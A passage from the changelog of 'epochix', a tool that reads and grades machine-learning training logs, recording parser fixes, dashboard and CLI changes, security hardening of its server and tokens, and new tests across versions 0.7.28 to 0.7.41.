  201" for 201 iterations. Each parser now says what it counts, and the frame
  carries it (`StoryFrame.counter`: `epoch`, `step`, `iteration` or `round`).
  The story, warnings, milestones, comparison narrative, Markdown, PDF and
  comparison reports, `epochix check` and the dashboard's axes name it, in
  all three languages. A count of readings says readings for such a run: a
  nanoGPT run told every 250 steps has nine readings, not nine steps. Over
  the 60 logs of the corpus, only the 10 without epochs read differently, and
  only in the counter's name. Both engines. Frames stored by an earlier
  version have no counter and read as epochs, as they did.
- **A LoRA run piped to `epochix -` or tailed over SSH is read as it trains.**
  Both read by line, and a run-long step bar ends no line until a checkpoint
  or the end of training, so such a run piped in on Linux or macOS, or tailed
  over SSH from any machine, showed nothing for hours. They now hand on the bar's finished redraws
  as the file tail does, and every other bar still waits for its line to end.
- **Piped input on Windows read every redraw of every bar.** Text-mode stdin
  ended a line at each carriage return, so each redraw of an epoch's progress
  bar was a reading: a recorded tqdm loop gave 1,442 metrics where its file
  gives 48. Stdin is now read as bytes on every platform.
- **A long progress-bar line no longer stops a pipe or an SSH tail.**
  `readline()` raised once 64 KiB arrived without a newline, a minute or two
  of tqdm output.

## [0.7.41] — 2026-11-22

### Added

- **Runs that count steps are told: nanoGPT, the PyTorch ImageNet example and
  a diffusers LoRA bar.** Three real runs were recorded, and each was misread
  or not read at all. nanoGPT's `step 250: train loss 2.4293, val loss
  2.4447` stored the validation loss as the training loss, its `iter` lines
  gave nothing, and the config it echoes first gave the run nine metrics. The
  ImageNet example's `Acc@1` rows and ` *` summary had nothing a parser read.
  The SDXL LoRA script's single tqdm bar, redrawn in place, was read in its
  final state only, and the story was told on `Process index: 0`. The
  universal parser now reads `val loss`-style pairs on a counted row and puts
  a run that prints only `step N` on a step axis. A new `progress_meter`
  parser reads the ImageNet layout, storing `Acc@k` as a fraction. A new
  `step_bar` parser reads each redraw of a `Steps` bar as it arrives. Echoed
  source lines are claimed. Every other log in the corpus tells exactly what
  it told before. Both engines. MLX-LM and kohya-ss were not recorded, and
  `docs/parsers.md` says so.
- **The dashboard works on a server that wants a token.** With
  `EPOCHIX_AUTH_TOKEN` set, the dashboard sent neither the `Authorization`
  header nor `?token=`, so it loaded no run and never went live. Open any page
  once with `?token=<token>`: the page removes the token from the address bar,
  keeps it for that tab and sends it on every request — the Bearer header to
  the API, and `?token=` on the WebSocket and SSE feeds only. No link carries
  it, and no exported report contains it. Opened without the token, or with a
  wrong one, the page says so in all three languages. `docs/deployment.md`
  described `epochix serve --auth user:password` and
  `EPOCHIX_AUTH_USER`/`EPOCHIX_AUTH_PASS`, none of which exist; it now
  describes the token.
- **An installed exporter plugin is used.** The `epochix.exporters` group was
  documented and loaded by nothing: with a plugin declaring `latex` installed,
  `epochix export --format latex` answered "Unknown export format". Its format
  is now written by `epochix export --format <name>`,
  `epochix run --export <name>`, `GET /api/export/<run-id>/<name>` and
  `epochix.export(run, "<name>")`. A plugin cannot take a built-in name
  (`html`, `pdf`, `md`, `json`, `gif`); one that declares it is not loaded,
  and a warning is logged. A plugin that raises, or returns without writing
  its file, is a failure naming the package it came from: exit 1 from the
  CLI, HTTP 500 from the server, `ExporterFailed` from Python. An unknown
  format is refused before anything is written, and the message lists every
  format that can be. The VS Code export picker offers the built-in formats
  only.

### Removed

- **The `epochix.metaphor_packs` and `epochix.tasks` plugin groups.** Both were
  documented and never loaded. An installed pack's cards appeared nowhere, and
  a task plugin's thresholds graded nothing: a log printing `wer` was graded
  by the built-in `nlp` task. Wiring them in would have put a pack's free text
  beside the grade, and regraded runs in the Python engine only, since the VS
  Code extension cannot load a plugin. Removed with them:
  `epochix.plugins.load_all_plugins`, `epochix.plugins.metaphor_loader` and
  `epochix.plugins.task_registry`. A package declaring either group is
  ignored, as it always was. A task's grade thresholds are set in
  `.epochix.yaml`, which both engines read.

### Fixed

- **A loss printed per batch is no longer judged as a loss measured per
  epoch.** The recorded LoRA run's only metric is the loss of the last batch,
  which moved by a factor of 2.6 between neighbouring readings on the median
  with nothing wrong. Its grade went F, F, A, F and ended on the luck of the
  last batch. It was told "past its best" from its second step and warned of
  divergence four times. A metric is now unsteady when, over its last 50
  readings, it changes direction at half of them or more *and* its median
  step between neighbouring readings is a quarter or more of the larger of
  the two. An unsteady story metric
  is graded I, with a grade note saying why, and its sentence gives the
  reading and both measurements. An unsteady training loss is warned of only
  for a jump more than 10 times its highest reading. Readings are stored and
  charted as logged, with nothing smoothed. Of the 60 logs in the corpus,
  only the LoRA run's story changes. Its first five frames are still told as
  any metric's would be, since five readings cannot tell a batch's luck from
  a real rise. Both engines, three languages.
- **A live run that pauses in its preamble is read in its own format.** 0.7.40
  chose the parser on a pause once any parser read a number, and setup lines
  have numbers. A pause after Lightning's `using: 0 IPU cores` or
  Ultralytics' `ping: 0.1 ms` chose the universal parser for good. Each run
  then gained three frames without an epoch, named `using` or `ping`. A
  pause on YOLO's first epoch did the same. A pause now chooses a parser only
  if that parser would tell something. Over every prefix of the 56 corpus
  logs, a pause chose a different parser than the full window at 46 prefixes
  under the 0.7.40 rule, and at 1 now, in a hand-written sample. Both engines.
- **A pytest run is not told as a training run.** pytest prints a failing
  test's source, so `val_loss = 0.42` in a test became one reading of
  `val_loss`. In VS Code, a pytest run of an ML project opened the dashboard
  on it. The lines of a `FAILURES` or `ERRORS` report are now claimed, and the
  extension's terminal detector scores neither them nor test ids. Every other
  log in the corpus is unchanged. Both engines.
- **The dashboard goes live behind a proxy that refuses WebSockets.** It chose
  SSE only when the browser had no WebSocket support, which no browser lacks,
  so behind such a proxy it waited on a socket that never opened. It now
  switches to SSE after two attempts that never open, resuming from the last
  frame it had. Both live clients also dropped a frame's milestones, which
  carry the frame's sequence number, so a live page lost nearly every
  milestone. The SSE client lacked activations and the final folds. And a
  reconnecting SSE feed replayed from where the first connection started
  rather than resuming. One message handler now serves both transports, and
  the feed resumes from `Last-Event-ID`.
- **`epochix serve` reads `EPOCHIX_HOST` and `EPOCHIX_PORT`.** `serve` ignored
  both, and no command read `EPOCHIX_PORT`. `serve`, `epochix <log>` and
  `epochix --live` now take the flag first, then the setting, then
  `127.0.0.1:7860`.
- **`epochix open` reads `EPOCHIX_HOST` and `EPOCHIX_PORT` too.** It was the
  one command still bound to `127.0.0.1:7860`, so with `EPOCHIX_PORT=9000` it
  served the run, and opened the browser, on the port epochix had been moved
  off. It now reads them as `epochix <log>` does, `--port` first, and warns
  when `EPOCHIX_HOST` binds beyond this machine without a token.
- **`epochix.serve(db=…)` and `epochix.visualize(run, db=…)` serve that
  database.** Both served `EPOCHIX_DB` instead: `serve` never read its `db`
  argument, and the app's startup replaced the store `visualize` set. So the
  dashboard `visualize` opened could not find its own run.
- **The VS Code extension's server ignores a token exported in your shell.**
  See the extension's changelog.
- **A run from `epochix.parse()` can be exported and compared without `db=`.**
  `parse()` keeps a run in memory, and `export()` and `compare()` looked for
  it in the configured database. So `export(parse("train.log"))` raised
  `ValueError: Run not found` in every format, and `compare(a, b)` returned
  its verdict with an empty narrative and no word why. `export()`,
  `compare()` and `visualize()` now look in `db=` if given, then in the store
  the run was parsed into, then in the configured database. `parse()` still
  writes nothing to disk. `export(run, "gif")` returned the path of a file it
  never wrote; it now writes the GIF, as the CLI does.
- **A run is compared, tabulated and animated on the metric its story ended
  on.** All three took the metric most of its frames carried. A story can
  start on one metric and move to another, so the Lightning demo, graded A-
  on `val_accuracy`, was compared as training accuracy and called not
  comparable with a Keras run told on `val_accuracy`. Two detection runs
  graded on mAP50 were ranked on their box loss, and the Lightning demo's
  default GIF animated nine epochs of training accuracy under "final grade
  A-". A run stopped right after its first validation pass now has one
  reading to compare and no default GIF; its training curve is still drawn
  when asked for by name.
- **The dashboard reads which way is better for a metric as the engine does.**
  It kept its own list of eleven lower-is-better names, and read 10 of the 34
  metric names in the corpus the wrong way up: `box_loss`, `cls_loss` and
  `dfl_loss` on every YOLO run, `log_loss`, `error_rate`, `eval0_loss`,
  `val_MAE` and `val_MSE` among them. On a YOLO run each falling loss had a
  red ▼, the learning meter emptied as `box_loss` improved, and the
  comparison said "higher is better". The dashboard now reads the engine's
  own rule, generated from Python. A name that says nothing either way, such
  as `eta`, is marked neither better nor worse.
- **A run's milestones are read back.** They were written to the database and
  never read, so a finished run's page, the snapshot and the JSON and HTML
  exports showed none, and the Markdown export had no Milestones section. The
  biggest jump and "training complete" were never stored at all, and the
  biggest jump was placed at the run's last epoch rather than where it
  happened. All are now stored, read back onto their frames and listed in
  the reports. The timeline shows one "Training complete" card, where a live
  run ended on two.
- **"New best" is announced once.** On six logs, the Hugging Face demo among
  them, a run told on its training loss until its first evaluation announced
  a new best again on `val_accuracy`: the engine started a fresh milestone
  tracker when it detected the task. One tracker now serves the whole run.
- **The notebook magics work as the quickstart shows.**
  - The quickstart's live cell, `%%epochix --live` over `!python train.py`,
    was run as Python: a `SyntaxError`, and a run stored with no frames. A
    cell is now all Python or all `!` shell commands, with `{variables}`
    expanded as IPython does; a cell mixing the two is refused.
  - The dashboard's server stopped half a second after the last line, so the
    page in the notebook went dead under the finished story. `%epochix`
    followed by `%%epochix --live` on the default port lost the live run to
    `SystemExit: 3`. Both magics now share one server per port for the life
    of the kernel, stopped by `%unload_ext epochix`.
  - A Python cell that printed without `flush=True` reached the dashboard
    only when it ended. The cell now runs unbuffered, until its process ends;
    interrupting the kernel stops it, and the run is told from what was
    printed.
  - A missing log, an unknown option, a bad `--port` and a port another
    program holds are each said in one line, with no page shown. The magic
    also says when the cell exited non-zero, and when nothing it printed was
    read as a metric.
- **Two stores opening a new database at once both open.** Creating the tables
  and switching a new file to WAL could collide, failing with `table runs
  already exists` or `database is locked`: the server and `epochix list`, say,
  or the extension and a live run. The tables are now created under one
  write lock, and the switch to WAL is retried for up to 5 seconds.
- **A project's own `.env` no longer stops epochix.** Settings are read from
  `.env` in the folder epochix runs from, and one line epochix does not own,
  such as `OPENAI_API_KEY=…`, made every command fail on start with a
  traceback. Such lines are now ignored. A setting that does not validate
  stops a command with one line naming it.
- **`epochix config set` refuses what it cannot set.** `config set nonsense 1`
  and `config set port abc` were written to `.env`, after which every command
  run from that folder failed, `config show` included. An unknown key, a
  value the setting cannot take and a value spanning lines are refused, and
  `.env` is left as it was. A key already in the file is replaced however it
  was written, and duplicates that would decide the value are removed.
- **`epochix open` checks its port before opening the browser.** With the port
  taken, the browser showed whatever was already listening there, such as
  another epochix answering "run not found". With `EPOCHIX_OPEN_BROWSER` off
  it prints the address, as `epochix <log>` does.
- **`epochix race -o` creates the folder it writes to,** as `export` does,
  where it raised a traceback.
- **`epochix prune` reaches the oldest runs.** It read only the newest 10,000,
  leaving out exactly the runs it exists to delete.
- **A port in TIME_WAIT passes the free-port check.** On Linux and macOS,
  stopping `epochix serve` and starting it again within about a minute was
  refused with "already in use", though the server would have started.
  `--host ::1` was refused the same way, and an address this machine does not
  have was called a busy port. The check now binds as the server does, and
  says "Cannot listen on …" for an address it cannot use.
- **`GET /api/raw/<run-id>` says when no lines were kept.** A run read without
  `EPOCHIX_KEEP_RAW_LINES` answered with an empty list, as if the log had
  been empty. It now answers 404 naming the setting, and `docs/config.md`
  says the kept lines are read back from this endpoint.
- **In VS Code, "Epochix: Export Run" exports, and a run's milestones are the
  same as everywhere else.** See the extension's changelog.

### Security

- **Binding beyond this machine without a token warns, from every command and
  the SDK.** Only `epochix serve --host` warned. With `EPOCHIX_HOST=0.0.0.0`,
  `epochix <log>` and `epochix --live` listened on every interface with no
  token, so anyone on the network could create and delete runs, and nothing
  said so. They now warn on stderr (`--json` keeps stdout to its one
  document). `epochix.serve` and `epochix.visualize` raise `PublicBindWarning`,
  a `UserWarning`, at the caller's line.
- **The reverse-proxy examples forward the client's address.** epochix accepts
  writes from loopback callers when no token is set, and trusts
  `X-Forwarded-For` from a proxy on the same machine. The nginx example set
  no such header, so every visitor reached epochix as a loopback caller and
  could create and delete runs. The nginx example now sets it (Caddy does by
  default). It also proxied under `/epochix/`, a sub-path the dashboard
  cannot work behind; it is now a server block for a host of its own.
- **`epochix config show` hides `auth_token` and `llm_key`.** It printed both in
  plain text, and its output is what gets pasted into bug reports.
  `config set` hides them too.

### Tests

- **`/sse/live` is tested against a real live run.** No test had requested
  it. The route, resuming by query and by header, the token and heartbeats are
  now driven against `epochix --live`, and a browser test watches a run
  through a proxy that answers every upgrade with 403.
- **macOS is tested after a change lands, not on every PR.** Its runners
  waited 15–18 minutes and were cancelled without running a step on four PRs
  in one afternoon. `macos.yml` runs the tests at the oldest and newest
  Python, the WebKit render and, for the first time on a Mac, the VS Code
  extension's host tests, on every push to `main`, weekly, on demand, and on
  a PR labelled `macos`. A red run opens one issue.
- **Coverage is measured, and what nothing executes is listed.** Coverage was
  configured and measured by nothing. One CI job now runs the unit and
  integration tests, and both framework-integration rows, under coverage,
  child processes included. It lists every file at 0%, every module under
  50% and every function never entered. The floor is 85.5%, just under the
  first measurement of 85.93%, so it catches only a drop. What it found is
  ROADMAP item 7.
- **Reading a log from standard input is tested.** The README's first
  command had never run in a test. A recorded log piped into the CLI must now
  be told as `corpus_truth.json` records it.
- **Everything the coverage run found unexecuted now has a test that runs
  it.** The SDK's `export`, `compare`, `visualize`, `serve` and `parse_string`;
  `epochix open`, `race`, `prune` and `config`; the notebook magics, in a real
  IPython shell; an exporter plugin installed as an installer leaves it;
  `GET /api/raw`; and the VS Code extension's commands, six of its eight never
  run before. Each runs against the real store, server or host, and most of
  the fixes above are what running them found.
- **The tests that need the wheel's assets run against the wheel.** The
  dashboard bundle and the brand mark are put into the package only when the
  wheel is built, so every CI job skipped the check that a run name cannot
  break out of the HTML export's `<script>` block, along with the export's
  version stamp and the watermark. A `packaged-assets` job now builds the
  wheel as the release does, fails if it lacks either asset, and runs those
  tests against what ships.
- **The VS Code extension and the Python engine are held to the same
  milestones,** 292 across the 60 corpus logs, in `corpus_truth.json`.

### Dependencies

- The lock CI installs moves to pydantic 2.14.3, FastAPI 0.162.5, SQLAlchemy
  2.0.58, Typer 0.29.1 and AnyIO 4.16.0, and to pytest-asyncio 1.5.0,
  pytest-benchmark 5.3.1 and Playwright 1.65.2 for the tests. The package's
  own version floors are unchanged.
- The dashboard is built with d3-path 3.1.1, d3-scale 4.0.3, d3-shape 3.2.1
  and Vite 8.3.8, and tested with Vitest 5.1.1.
- The extension's tooling: vsce 4.1.1, ovsx 1.4.0, ESLint 10.15.0,
  typescript-eslint 8.73.0 and glob 14.0.6.

---

## [0.7.40] — 2026-11-03

### Fixed

- **A live run that pauses after its first line is read in its own format.**
  When a live stream goes quiet before 200 lines have arrived, the parser is
  chosen on what has arrived, so a short run is told while it runs. It was
  chosen even when nothing readable had arrived. CatBoost prints `Learning rate
  set to 0.108196` and then trains, so a first round slower than the 1.5 s wait
  had the parser chosen on that one line: the universal parser, for the whole
  run. A recorded run's 30 rounds were told without their iteration, under the
  name `test`, and its record kept the placeholder parser `unknown`. A Keras run
  that paused in its preamble had its record name the universal parser. A
  parser is now chosen on a pause only once a line carries a metric some parser
  reads; a plugin's format is still chosen at once. Both engines.
- **`pip install epochix` no longer allows a Typer that crashes the CLI.** The
  floor was `typer>=0.15`, and before 0.18 Typer crashes on `--help` or a
  missing argument with current Click, which it does not cap. It is now
  `typer>=0.18`.

### Tests

- **The tests run every week against the newest version of every dependency.**
  CI installs the lock while users get the newest release, so pytest 9.2 and
  Typer 0.27 broke tests that no CI run saw. A weekly job upgrades the lock,
  runs the suites and the framework integrations on it, and keeps one issue open
  while they fail. Dependabot now moves the lock, not the floors.
- **Benchmarks compare a change with its base branch on one runner.** GitHub's
  runners come in two speeds, so separate runs could not be compared. A parser
  more than 10% slower than base fails by name, and the pytest cap from 0.7.39
  is lifted.
- **The CLI tests assert the refusal, not how Typer prints it.** Typer 0.27
  writes a missing argument as `{run_id}`.

---

## [0.7.39] — 2026-10-30

### Fixed

- **`GridSearchCV` with `return_train_score` reports the test score.** A row
  reading `score=(train=0.995, test=0.940)` was read as its first number, so a
  recorded search that printed a best score of 0.9538 was reported as 0.9913:
  how well the model fit its training data, under the name of the result. The
  named form, `accuracy: (train=…, test=…)`, did not match at all. Both now
  read the test score, in both engines.
- **A real `transformers` 4 run keeps its evaluations.** The Trainer's progress
  bar can share a line with the results it prints, and only a line starting
  with `{` was read, so a recorded run lost 9 of its 10 evaluations and its
  first training loss. Both engines now read past the bar.
- **A divergence warning states its readings and stands only while it is
  true.** "The loss is climbing away from where it started" compared against
  the best reading, not the first, so it fired on a loss still below its start,
  and it and the "spiked" warning stood to the end of a run whose last reading
  was its best. They now quote the readings and the 10x threshold in all three
  languages, and a `divergence_cleared` withdraws them once the training loss
  beats its best from before the rise. A NaN is not withdrawn. A falling
  negative loss no longer reports a spike, and the spike warning fires once in
  both engines, where Python repeated it on every jump.
- **Early frames read the history of their own reading.** The engine holds a
  run's first readings until it can tell the task, and each frame then built
  from them read the later readings too. A spike in those readings could go
  unreported and a learning-rate drop could vanish. On 6 of the 50 bundled logs
  a first frame was graded D "on improvement" from one reading, and on 11 its
  skill scores used later values. No log's final grade or metric changes.
  CatBoost's held rounds had the same fault and are fixed with it.

### Tests

- **Real recordings of Keras 2, `transformers` 4 and `GridSearchCV`,** six logs
  with their scripts. These formats were only hand-written samples before. Keras
  2 and plain `GridSearchCV` were already read correctly and are now pinned.
- **The benchmark job runs again, and fails if the benchmarks crash.**
  pytest-benchmark 5.3.0 breaks on pytest 9.2, and `|| true` hid all seven
  erroring at setup. The `dev` extra now caps pytest below 9.2.

---

## [0.7.38] — 2026-10-30

### Fixed

- **A live run no longer says "Training complete" while it is training.** The
  timeline showed the card whenever the page was not marked live, and a page
  sets the run a moment before it marks it live, so every live run opened in
  the dashboard said it had finished. The card now goes by the run's record,
  which says so only when the stream has ended; a page watching when that
  happens shows it then, with the run's summary.
- **The plateau warning gives its advice only where the log supports it.** It
  said "Progress has slowed … a lower learning rate may restart progress" of
  runs that had made none: a CatBoost run whose AUC is 1.0 every round was told
  to restart progress. Where the metric has moved less than 1% since its first
  reading, or nothing says which way it runs, the warning now states its
  measurement alone. A run that improved and then flattened keeps the advice.

---

## [0.7.37] — 2026-10-29

### Fixed — a grade only where the log supports one

- **A metric nothing says the direction of is no longer graded.** For a run
  whose story metric has a name that does not say which way is better, with no
  `.epochix.yaml` to say either, the engine assumed higher was better and
  graded the improvement on that. A recorded CatBoost run whose AUC is 1.0
  every round came out D. It is now an "I", in both engines, and the card
  under it says it was not graded and why, in English, French and Persian,
  instead of claiming the letter came from thresholds or improvement.
- **Awakening no longer says the run has just begun.** It is told whenever a
  run has advanced less than 10% — by the clock when the run's length is
  known, otherwise by how much of the possible improvement it has realised —
  so "an opening reading" and "only beginning" were false of any run that
  stays near its first reading, at any epoch. The Awakening stories, for every
  task in all three languages, now state the reading and name the phase.
- **The phase journey's flavour lines are gone** — "first signal from noise",
  "beyond memorisation" and the rest were English-only and not drawn from the
  log.

### Fixed — the learning curve's grade lines are the grader's

- **The dashed grade lines did not match the grades.** They were a typed copy
  of classification's bands (A+ 0.97, A 0.93, … C 0.55), drawn for every
  percentage metric. The engine grades classification at A+ 0.95, A 0.90, …
  C 0.60, detection's mAP from 0.75 down, and AUC on bands of its own: a run
  graded A+ at 0.95 sat below the chart's A+ line. The engine now records the
  bands a letter was measured against — a project's own `.epochix.yaml` bands
  included — and the chart draws exactly those, in the dashboard and the
  VS Code panel; a run graded on improvement shows none.
- **The grade letters no longer pile up.** A+ to C sit close together near
  the top; a letter too close to the one above is now left out, its line kept.

---

## [0.7.36] — 2026-10-26

### Fixed — the Engineer panel names its chart

- **The Engineer panel titled its second chart "Accuracy" for every run**, with
  a legend reading "primary metric": a CatBoost AUC was charted as accuracy.
  The chart is now titled by the metric the story is told on, as its frames
  name it ("Val score", "Val AUC", "mAP"), and says "Accuracy" only when the
  story is told on accuracy. Its best-value star follows that metric's
  direction, from the dashboard's shared lower-is-better list rather than the
  panel's own shorter copy.
- A chart with no readings no longer shows a legend: a run without a loss
  showed "best val ★" on an empty loss chart.

---

## [0.7.35] — 2026-10-26

### Fixed — a live run says what it is while it runs

Real runs were driven through `epochix --live` with the stream held open: a
CatBoost classifier, a CatBoost run whose AUC is 1.0 every round, and a Keras
run. CatBoost read correctly live — every round told as it arrived, and the
flat run's rows released after ten rounds rather than held for good — but the
dashboard was wrong in three ways.

- **The learning curve drew a live run under the wrong metric.** A run's record
  is created before its metric is known, holding `val_loss` and parser
  `unknown`, and only the end of the stream corrected it — which a live run
  never reaches. The curve read the record, so a live Keras run's validation
  accuracy (29% → 96%) was drawn as a falling "val loss" line for as long as
  it ran, and the run list called it CUSTOM. The record is now written as
  soon as the task, parser and story metric are known, and the curve takes
  the metric from the frames.
- **"In plain English" called any rising number between 0 and 1 accuracy.** A
  CatBoost AUC climbing from 0.979 to 0.992 read "97.9% to 99.2% accuracy"
  and "gets more than 9 in 10 right on data it hasn't seen"; so did AUC, F1,
  mAP50 and R² runs. It now goes by the metric's name: accuracy is told as
  accuracy, the "N in 10 right" meter appears only for validation accuracy,
  a loss that fell is "reduced", and any other metric is told by its own name
  without saying it improved.
- **The epoch count was one short for logs that count from 0.** Sixty
  CatBoost rounds read "over 59 epochs"; so did XGBoost and Lightning's
  `Epoch 0:` logs.

A CatBoost run whose AUC never moves is now a recorded fixture, pinned for both
engines.

---

## [0.7.34] — 2026-10-26

### Changed

- **The dashboard's charts are drawn by Chart.js 4.6.1** (was 4.4.4), and the
  dashboard is built with Vite 8.3.5 and vite-plugin-singlefile 2.3.4. A real
  run's charts were compared between the two Chart.js versions and look the
  same.

### Internal — which test logs are real

- **Every test log now says whether it is a recording.** `tests/fixtures/logs/`
  has a README listing each log as a recorded run, with the script that
  produced it, or a hand-written format sample, with the layout it imitates
  and whether a library really prints it; a test fails on a log in neither
  list. Checking them found that the `pytorch_lightning_*` samples are not
  Lightning's layout (they are a hand-written loop's tqdm bars) and that
  `yolo_100ep` and its siblings match no Ultralytics version. No parser code
  exists only for an invented layout.
- **New and re-made recordings, each with its script:** a hand-written PyTorch
  loop with tqdm bars, and Accelerate and fastai runs whose 0.5.16 captures had
  no script.
- **Corrected:** 0.7.33 said the extension replays 3,876 recorded parser calls.
  The test feeding real logs split every progress-bar redraw into a line of
  its own, which the pipeline never does; read as the pipeline reads them,
  there are about 2,900, and the extension still matches Python on all of
  them.
- CI no longer waits for hours on a slow package mirror: the browser job's
  system-package install is limited and retried.

---

## [0.7.33] — 2026-10-21

### Fixed — CatBoost with two eval sets

- **A run with two eval sets was told on the wrong curve.** CatBoost prints
  `test: … test1: … best: …`, and its running best and overfitting detector
  follow the **last** eval set. Epochix compared the best with the first, so
  a falling RMSE was called a score, and the run was told on its training
  loss and graded F, "past its best". Both sets also took one name, so the
  one CatBoost tracks was dropped. `test1`, `test2` are now numbered eval
  sets: the last is the validation curve, the earlier ones are kept as
  `eval0_…`. Two more real CatBoost runs are recorded and pinned — two eval
  sets, and no eval set at all. (`custom_metric` was checked as well: CatBoost
  prints nothing extra for it.)

### Internal — the extension's parsers are checked line by line

- The parsers exist twice, in Python and in the extension's TypeScript, and
  the ports had drifted and brought back fixed bugs before. Every line a
  Python test feeds a parser — every real log in the repository among them —
  is now recorded with what the parser returned, and the extension's test
  suite replays all of it through its own parsers: 3,876 calls, matching
  today. It caught the CatBoost fix above when only the Python half was in.

---

## [0.7.32] — 2026-10-20

### Fixed — CatBoost, checked on a real run for the first time

CatBoost was listed as supported, but no real CatBoost output had ever been
read. Two runs are now recorded (`tests/fixtures/logs/boosting_real_source.py`)
and pinned for both engines; reading them found two faults.

- **An AUC was told as a loss.** CatBoost prints `test: 0.9790356` with the
  metric's name nowhere on the line, and every such value was called a loss. A
  classifier whose AUC climbed from 0.979 to 0.992 was told "past its best".
  The direction comes from CatBoost's own running best, printed on every row:
  a best that follows the maximum makes the value a **score**, one that
  follows the minimum a **loss**. Rows are held until a row shows which;
  a metric that never moves is told as `metric`, claiming neither, and a
  live run is never held for more than ten rounds.
- **Its timing was charted as a metric.** `total: 137ms remaining: 8.11s`
  became a series called "ms remaining" on every row. A metric name can no
  longer start inside a word or a number.
- CatBoost's closing `bestTest =` / `bestIteration =` lines are claimed, so no
  other parser reads them as a new measurement.
- `score`, `val_score` and `train_score` are pinned higher-is-better
  (scikit-learn's convention). Unpinned, they took a CUSTOM run's
  lower-is-better default.
- **VS Code:** a parser that returns rows it held back together with the
  current one now gets a frame for each round; the extension had folded them
  into one reading.

### Changed — a first look with nothing loaded

- **The empty panel says what Epochix reads**: what a training run prints,
  the loss and accuracy at each epoch, not your source code. Both reports that
  reached the tracker from outside in the first month were filed from an empty
  panel, and one expected Epochix to read their code.
- **The report button with nothing loaded asks first.** It offers the demo and
  opening a log file (in VS Code) or how to load a run from a terminal, before
  a report. A report filed anyway asks what you were trying to do and what you
  expected to see, rather than "what looks wrong" with nothing on screen. In
  English, French and Persian.

### Dependencies

- Development tooling updates for the frontend and the extension (#106, #107,
  #108, #111, #112).

---

## [0.7.31] — 2026-10-07

### Fixed — every report says how its grade was reached

- **The PDF report and the run comparison did not say it.** 0.7.29 recorded,
  for every reading, whether its letter came from fixed thresholds or from how
  far the metric improved, and the dashboard and the Markdown report said
  which. The PDF cover and the comparison table (Markdown and PDF) did not: a
  run graded on how far its loss fell read there as if it had been graded on
  a scale, and two runs graded the two different ways sat side by side with
  letters that do not compare. Both now carry the sentence, in the reader's
  language, before the grade note.

### Fixed — a changed thresholds file applies to the open run

- **The VS Code panel read `.epochix.yaml` once**, when its run started, so a
  file added or edited while a run was on screen applied from the next run
  only. The panel now watches every folder the file is read from and, when it
  appears, changes or goes away, reads the open run again from its start with
  the new thresholds. (A run too long to keep in memory — over 32 MB of
  output — says the change applies from the next run instead.)
- **`EPOCHIX_GRADE_CONFIG` can name a folder** to look for the file from, as
  well as the file itself or `off`. The extension starts its Python server in
  a temporary folder and used to pass the path of the workspace's file — only
  if there was one at start-up, so a file created later was never found. It
  passes the workspace folder now, and each new run reads the file as it is.

---

## [0.7.30] — 2026-10-06

### Fixed

- **The VS Code extension decides for itself when a `.epochix.yaml` sets
  nothing.** A blank file, one whose every line is a comment, or one holding
  only a document marker sets nothing, as the command line reads it. The
  extension left that to its YAML library, and js-yaml 5 throws on an empty
  document where 4 did not: the panel would have called an empty file "not
  valid YAML". Found by Dependabot's js-yaml 5 pull request failing the
  loader's golden test; three more such files are now in the golden.

### Dependencies

- The extension reads `.epochix.yaml` with js-yaml 5 (from 4), and its
  development tooling is updated (typescript-eslint and two more). The
  dashboard builds with vite 8.3.2 and is tested with the current vitest.
  None of these changes what a run is told or graded; the extension's
  thresholds-file golden test passes unchanged on js-yaml 5.

---

## [0.7.29] — 2026-10-02

### Changed — F1 is graded on accuracy's bands

- **An F1 was graded on how far it had moved**, so a run going 0.90 → 0.91 was
  a C−: the letter described how little the metric changed, beside a number
  that reads as strong. F1 (`f1`, `val_f1`) now shares accuracy's bands. This
  is a decision, not a derivation, and is recorded as one in `grade.py`: F1's
  floor follows the class balance — but so does accuracy's, and accuracy has
  always been graded on fixed bands, with the card saying the grade does not
  know the dataset. A project that knows its class balance can set its own
  bands with a `val_f1` entry in `.epochix.yaml`. PR AUC is unchanged.

### Fixed — the grade card says how this run was graded

- **Every reading records how its letter was reached** — against fixed
  thresholds, or by improvement since the first reading (`grade_basis`, in
  both engines, stored with the run, in the JSON export). The card under the
  grade showed one sentence naming both ways; it now shows the one that
  applies, and follows the reading in view when a run's story metric changes
  part-way. The Markdown report has the same line. A run stored by an older
  version keeps the sentence that names both.

### Fixed — the VS Code extension reads `.epochix.yaml`

- **The panel graded with the built-in thresholds** whatever the workspace's
  `.epochix.yaml` said, so the same log could get one grade in the panel and
  another from `epochix run`. The extension reads the file now — from the
  workspace's first folder upwards, then `~/.epochix` — with the same rules as
  the command line: a task's entry applies to that task's main metric, a
  metric's entry to that metric, and the order of the numbers says whether
  lower is better. Its loader is a port of the Python one and replays the
  Python loader's reading of a set of sample files.
- **The Python server it starts is told the workspace's file**, so a run
  stored through it is graded the same way. It was started from a temporary
  folder and would not have found it.
- A metric entry for a name epochix does not recognise (`my_score:`) was
  stored under `custom` and never applied. It keeps its own name.

### Fixed — the extension package

- **The package left out its changelog and shipped its lint configuration.**
  `CHANGELOG.md` was in `.vscodeignore`, so the Marketplace and Open VSX had
  nothing for the extension's Changelog tab; `eslint.config.mjs` was not, so
  every user downloaded it.

---

## [0.7.28] — 2026-10-02

### Fixed — custom grade thresholds were documented and read by nothing

- **A `.epochix.yaml` had no effect.** The README told people to put one in
  their project to set their own grade cut-offs. A loader existed, with unit
  tests, and so did grading code that accepted its result — and nothing
  connected them: no run ever read the file. A file making everything under
  99.5% accuracy an F still graded 90% an A. The command line, the server and
  the Python SDK read it now. (The VS Code extension's panel still grades with
  the built-in thresholds; see `ROADMAP.md`.)
- **A task's entry applies to that task's main metric only** — a
  `classification` entry to accuracy, `detection` to mAP50, and so on
  (`docs/config.md` has the table). Before, the grading code would have
  applied a `regression` entry, which holds error bands, to an R²: 0.99 graded
  B. An entry named after a metric (`val_f1`, `R2`) sets bands for that metric
  in any run.
- **The order of the numbers says whether lower is better**, so an entry
  cannot be applied upside down, whatever the metric is called.
- **A `regression`, `generative` or `custom` entry grades the run on your
  bands.** Those are graded on improvement by default, because a log cannot
  say what a good MAE is; the entry supplies it.
- **Mistakes in the file are reported, not guessed at.** An unknown grade
  label would have raised an error in the middle of a run. It, a threshold
  that is not a number, and thresholds that are not in order are skipped and
  listed by `epochix check`, which also prints the file in use and whether any
  entry applies to the log.
- `EPOCHIX_GRADE_CONFIG` names a thresholds file directly, or switches the
  lookup off with `off`.
- **The template is `.epochix.example.yaml`, and copying it changes nothing.**
  The old one sat at the repository root under the live name, with a
